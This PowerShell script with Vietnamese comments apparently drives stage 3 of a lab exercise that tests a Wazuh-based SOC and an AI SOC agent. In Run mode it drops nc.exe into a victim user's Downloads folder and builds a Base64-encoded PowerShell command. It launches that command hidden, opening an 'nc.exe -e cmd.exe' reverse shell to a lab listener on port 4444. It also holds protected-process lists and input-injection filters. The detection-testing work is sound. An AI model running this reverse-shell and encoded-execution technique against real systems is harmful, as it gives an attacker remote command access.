<#
.SYNOPSIS
    Script kiem thu Man 3 (Victim Windows 10) theo Huong 2: dung cong cu Red Team (nc.exe) + TI cong dong.

.ENCODING-REQUIREMENT (QUAN TRONG - PowerShell 5.1 tren Windows 10)
    File nay chua nhieu chuoi tieng Viet co dau. Neu luu dang UTF-8 KHONG BOM,
    PowerShell 5.1 se doc sai encoding, vo chu hoac loi parse quanh dau nhay.
    => LUU FILE O DINH DANG "UTF-8 with BOM".

    Cach 1 (Notepad++): Encoding -> UTF-8 with BOM -> Save.
    Cach 2 (VS Code)  : Chon "UTF-8 with BOM" o thanh trang thai goc phai -> Save.
    Cach 3 (PowerShell - tu dong them BOM):
        $c = Get-Content .\Invoke-LabStage3.ps1 -Raw
        [IO.File]::WriteAllText("$PWD\Invoke-LabStage3.ps1", $c, [Text.UTF8Encoding]::new($true))

    Neu muon tranh hoan toan van de encoding, co the strip dau tieng Viet
    (xem phu luc cuoi file nay).

.DESCRIPTION
    2 che do: Prepare (chuan bi & xac minh TI) va Run (kich hoat Man 3).
    Yeu cau chay tren VM Victim Windows 10 voi quyen Administrator.
#>

[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)]
    [ValidateSet("Prepare", "Run")]
    [string]$Mode,

    [string]$StagingDir = "C:\LabStaging\",

    [string]$ToolPath = "C:\LabStaging\nc.exe",

    [string]$TargetDir = "C:\Users\victim2\Downloads\",

    [string]$TargetFileName = "nc.exe",

    [string]$ListenerIP = "192.168.63.199",

    [int]$ListenerPort = 4444
)

# ============================================================================
# 0. HANG SO & HAM TIEN ICH
# ============================================================================

# FIX #2: bo sung day du DEFAULT_PROTECTED_IPS cua firewall_tools.py
$ProtectedIPs = @(
    "0.0.0.0",
    "127.0.0.1",
    "192.168.63.1",     # gateway lab
    "192.168.63.134",   # Wazuh Manager
    "192.168.63.138",   # soc-ai-agent
    "192.168.171.1",    # gateway pfSense / WAN
    "192.168.171.2",
    "192.168.171.34",   # SOC Server
    "192.168.214.1",
    "192.168.214.10",
    "192.168.45.1",
    "192.168.45.10",
    "192.168.45.17",
    "192.168.1.1"
)

# FIX #3: danh sach ten tien trinh bi bao ve (dong bo voi kill-process.cs
#         va quarantine-file.cs cua Wazuh Active Response mac dinh)
$ProtectedProcessNames = @(
    'system', 'system idle process', 'idle', 'registry', 'memcompression',
    'smss', 'csrss', 'wininit', 'winlogon', 'services', 'lsass',
    'svchost', 'explorer', 'cmd', 'powershell', 'pwsh', 'conhost',
    'dwm', 'sihost', 'taskhostw', 'taskmgr', 'regedit', 'mmc',
    'dllhost', 'rundll32', 'spoolsv', 'audiodg', 'fontdrvhost',
    'userinit', 'ctfmon', 'werfault', 'sihost', 'wudfhost',
    'msiexec', 'trustedinstaller',
    'ossec-agent', 'wazuh-agent', 'wazuh-execd', 'wazuh-agentd',
    'msmpeng', 'msmpsvc', 'mpdefendercoreservice', 'nissrv',
    'securityhealthservice', 'securityhealthsystray', 'smartscreen'
)

# FIX #3: danh sach phan mo rong duoc phep (dong bo voi _EXECUTABLE_EXTENSIONS
#         trong wazuh_tools.py)
$ExecutableExtensions = @(
    '.exe', '.com', '.scr', '.bat', '.cmd', '.pif',
    '.dll', '.sys', '.ps1', '.psm1',
    '.vbs', '.vbe', '.js', '.jse', '.wsf', '.wsh',
    '.msi', '.msp', '.hta', '.cpl',
    '.jar', '.py', '.sh', '.bin'
)

function Test-PrivateIP {
    # FIX #2: dung [IPAddress]::TryParse de validate dinh dang IPv4,
    #         va chan dia chi network (.0) / broadcast (.255)
    param([string]$IP)

    $ipObj = $null
    if (-not [System.Net.IPAddress]::TryParse($IP, [ref]$ipObj)) {
        return $false
    }
    if ($ipObj.AddressFamily -ne [System.Net.Sockets.AddressFamily]::InterNetwork) {
        return $false  # Khong phai IPv4
    }

    $b = $ipObj.GetAddressBytes()

    # Chan network address (.0) va broadcast address (.255) cua /24
    if ($b[3] -eq 0 -or $b[3] -eq 255) {
        return $false
    }

    # RFC1918
    if ($b[0] -eq 10) { return $true }
    if ($b[0] -eq 192 -and $b[1] -eq 168) { return $true }
    if ($b[0] -eq 172 -and $b[1] -ge 16 -and $b[1] -le 31) { return $true }

    return $false
}

function Test-ProtectedIP {
    param([string]$IP)
    return $ProtectedIPs -contains $IP
}

function Assert-SafeInputs {
    Write-Host "[*] Kiem tra an toan dau vao..." -ForegroundColor Cyan

    # --- 1. IP listener: phai la Private RFC1918, khong phai network/broadcast ---
    if (-not (Test-PrivateIP -IP $ListenerIP)) {
        throw "ABORT: IP listener '$ListenerIP' khong phai dia chi host hop le trong dai Private RFC1918 (hoac la .0/.255)."
    }

    # --- 2. IP listener: khong duoc trung IP ha tang protected ---
    if (Test-ProtectedIP -IP $ListenerIP) {
        throw "ABORT: IP listener '$ListenerIP' nam trong danh sach ProtectedIPs. Dung IP listener phu khac."
    }

    # --- 3. TargetDir phai nam trong vung FIM duoc phep ---
    $allowedFimPaths = @(
        "C:\Users\victim2\Downloads\",
        "C:\Users\victim2\Desktop\"
    )
    $targetDirNormalized = $TargetDir.TrimEnd('\') + '\'
    $isAllowed = $false
    foreach ($p in $allowedFimPaths) {
        if ($targetDirNormalized -like "$p*") { $isAllowed = $true; break }
    }
    if (-not $isAllowed) {
        throw "ABORT: TargetDir '$TargetDir' khong nam trong vung FIM duoc phep ($($allowedFimPaths -join ', '))."
    }

    # --- 4. TargetFileName: khong rong, khong chua path separator / ky tu cam ---
    if ([string]::IsNullOrWhiteSpace($TargetFileName)) {
        throw "ABORT: TargetFileName rong."
    }
    if ($TargetFileName -match '\.\.') {
        throw "ABORT: TargetFileName '$TargetFileName' chua '..' (path traversal)."
    }
    if ($TargetFileName -match '[\x00-\x1f\x7f;|&`$<>]') {
        throw "ABORT: TargetFileName '$TargetFileName' chua ky tu shell injection bi chan."
    }
    if ($TargetFileName -match '[\\/]') {
        throw "ABORT: TargetFileName '$TargetFileName' chua path separator ('\' hoac '/'). Chi duoc truyen ten file."
    }
    if ($TargetFileName -match '[ .]$') {
        throw "ABORT: TargetFileName '$TargetFileName' ket thuc bang dau cham hoac khoang trang (Windows se tu dong strip)."
    }

    # --- 5. Phan mo rong phai thuoc danh sach executable cho phep ---
    $ext = [IO.Path]::GetExtension($TargetFileName).ToLower()
    if ($ExecutableExtensions -notcontains $ext) {
        throw "ABORT: Phan mo rong '$ext' khong thuoc _EXECUTABLE_EXTENSIONS cho phep ($($ExecutableExtensions -join ', '))."
    }

    # --- 6. Basename khong duoc trung ten tien trinh bi bao ve ---
    $baseName = [IO.Path]::GetFileNameWithoutExtension($TargetFileName).ToLower()
    if ($ProtectedProcessNames -contains $baseName) {
        throw "ABORT: Basename '$baseName' trung ProtectedProcessNames (kill-process.cs / quarantine-file.cs se tu choi). Doi ten file khac."
    }

    Write-Host "[+] Tat ca kiem tra an toan dau vao deu PASS." -ForegroundColor Green
}

# ============================================================================
# 1. CHE DO PREPARE
# ============================================================================

function Invoke-Prepare {
    Write-Host "`n=== CHE DO PREPARE ===" -ForegroundColor Yellow

    if (-not (Test-Path $StagingDir)) {
        New-Item -ItemType Directory -Path $StagingDir -Force | Out-Null
        Write-Host "[+] Da tao thu muc staging: $StagingDir"
    } else {
        Write-Host "[i] Thu muc staging da ton tai: $StagingDir"
    }

    $victimDownloads = "C:\Users\victim2\Downloads\"
    if (-not (Test-Path $victimDownloads)) {
        throw "ABORT: Thu muc '$victimDownloads' khong ton tai. Kiem tra lai user victim2."
    }
    Write-Host "[+] Thu muc Downloads cua victim2 ton tai."

    if (-not (Test-Path $ToolPath)) {
        throw "ABORT: Khong tim thay binary tai '$ToolPath'. Dat nc.exe (hoac chisel) vao staging truoc."
    }
    $fileInfo = Get-Item $ToolPath
    Write-Host "[+] Tim thay binary: $($fileInfo.FullName) ($($fileInfo.Length) bytes)"

    $hash = (Get-FileHash -Path $ToolPath -Algorithm SHA256).Hash.ToLower()
    Write-Host "`n[*] SHA-256 cua binary (lowercase):" -ForegroundColor Cyan
    Write-Host $hash -ForegroundColor White

    # FIX #4: docker exec soc-ai-agent chay tren SOC Server (192.168.171.34), KHONG phai Kali
    Write-Host "`n[*] Sao chep lenh sau va chay tren SOC Server (192.168.171.34) de kiem tra TI:" -ForegroundColor Cyan
    $tiCmd = "docker exec soc-ai-agent python3 -c `"from tools.threat_intel_tools import tool_check_file_hash; print(tool_check_file_hash('$hash'))`""
    Write-Host $tiCmd -ForegroundColor White

    Write-Host "`n[!] LUU Y: Khong goi API /api/misp de tu nap hash vao MISP Vault." -ForegroundColor Yellow
    Write-Host "[!] Neu muon quay canh Web GUI goi API tuoi (khong dung TI_CACHE), restart container soc-ai-agent sau buoc verify." -ForegroundColor Yellow
    Write-Host "`n=== PREPARE HOAN TAT ===" -ForegroundColor Green
}

# ============================================================================
# 2. CHE DO RUN
# ============================================================================

function Invoke-Run {
    Write-Host "`n=== CHE DO RUN (KICH HOAT MAN 3) ===" -ForegroundColor Yellow

    if (-not (Test-Path $ToolPath)) {
        throw "ABORT: Binary nguon '$ToolPath' khong ton tai. Chay -Mode Prepare truoc."
    }

    $targetFullPath = Join-Path $TargetDir $TargetFileName
    $targetProcName = [IO.Path]::GetFileNameWithoutExtension($TargetFileName)
    $logFile = Join-Path $StagingDir "stage3.log"

    # Xay dung lenh PowerShell goc se duoc ma hoa Base64 UTF-16LE
    # Luu y cu phap nc.exe (Nmap): nc.exe -e cmd.exe <host> <port>
    $innerCommand = @"
`$ErrorActionPreference = 'Stop'
Copy-Item -Path '$ToolPath' -Destination '$targetFullPath' -Force
Start-Process -FilePath '$targetFullPath' -ArgumentList @('-e','cmd.exe','$ListenerIP','$ListenerPort') -WindowStyle Hidden
("executed at `$(Get-Date -Format o)") | Out-File -FilePath '$logFile' -Append -Encoding ascii
"@

    # Ma hoa Base64 UTF-16LE
    $bytes = [System.Text.Encoding]::Unicode.GetBytes($innerCommand)
    $encodedCommand = [System.Convert]::ToBase64String($bytes)

    Write-Host "`n--- LENH GOC (TRUOC KHI MA HOA) ---" -ForegroundColor Cyan
    Write-Host $innerCommand -ForegroundColor White
    Write-Host "`n--- CHUOI BASE64 (UTF-16LE) ---" -ForegroundColor Cyan
    Write-Host $encodedCommand -ForegroundColor White
    Write-Host "`n[!] Chuoi Base64 nay se duoc AI giai ma bang tool_decode_base64. Doi chieu ket qua tren Web GUI." -ForegroundColor Yellow

    $confirmation = Read-Host "`nBan co chac muon thuc thi payload? (yes/no)"
    if ($confirmation -ne "yes") {
        Write-Host "[i] Da huy thuc thi." -ForegroundColor Yellow
        return
    }

    Write-Host "`n[*] Dang thuc thi powershell.exe -EncodedCommand ..." -ForegroundColor Cyan
    $proc = Start-Process -FilePath "powershell.exe" `
        -ArgumentList "-NoProfile", "-EncodedCommand", $encodedCommand `
        -PassThru -WindowStyle Hidden

    Write-Host "[+] Da spawn powershell.exe con (PID: $($proc.Id))." -ForegroundColor Green
    Write-Host "[i] powershell.exe con se tu thoat sau ~1s sau khi Copy-Item + Start-Process xong." -ForegroundColor DarkGray
    Write-Host "[i] Kiem tra listener tren Kali phu ($ListenerIP`:$ListenerPort) de xac nhan phien ket noi." -ForegroundColor Yellow

    # FIX #1: cho 1 chut de nc.exe kip khoi tao, sau do kiem tra THEO TEN TIEN TRINH MUC TIEU
    Start-Sleep -Seconds 3
    Write-Host "`n[*] Cho 15s de quan sat phan ung cua SOC..." -ForegroundColor Cyan
    Start-Sleep -Seconds 15

    # --- Kiem tra tien trinh MUC TIEU (khong phai powershell.exe con) ---
    $targetProcs = @(Get-Process -Name $targetProcName -ErrorAction SilentlyContinue)
    if ($targetProcs.Count -gt 0) {
        Write-Host "[i] Tien trinh '$targetProcName' VAN DANG CHAY (kill-process chua hieu luc hoac chua chay)." -ForegroundColor Yellow
        Write-Host "    PIDs: $($targetProcs.Id -join ', ')" -ForegroundColor Yellow
    } else {
        Write-Host "[+] Tien trinh '$targetProcName' DA DUNG (co the do !kill-process)." -ForegroundColor Green
        Write-Host "    Kiem tra lai terminal Kali phu de thay phien da bi ngat." -ForegroundColor Green
    }

    # --- Kiem tra file trong Downloads con ton tai khong (quarantine-file se move di) ---
    if (Test-Path $targetFullPath) {
        Write-Host "[i] File '$targetFullPath' VAN CON trong Downloads (quarantine-file chua chay hoac chua hoan tat)." -ForegroundColor Yellow
    } else {
        Write-Host "[+] File '$targetFullPath' KHONG CON trong Downloads (co the da bi quarantine-file move)." -ForegroundColor Green
    }

    # --- Kiem tra log thuc thi (bang chung Start-Process da chay) ---
    if (Test-Path $logFile) {
        Write-Host "`n[i] Log thuc thi ($logFile):" -ForegroundColor DarkGray
        Get-Content $logFile -Tail 3 | ForEach-Object { Write-Host "    $_" -ForegroundColor DarkGray }
    }

    Write-Host "`n=== RUN HOAN TAT ===" -ForegroundColor Green
}

# ============================================================================
# 3. DIEM VAO CHINH
# ============================================================================

try {
    Assert-SafeInputs

    switch ($Mode) {
        "Prepare" { Invoke-Prepare }
        "Run"     { Invoke-Run }
    }
}
catch {
    Write-Host "`n[LOI] $($_.Exception.Message)" -ForegroundColor Red
    exit 1
}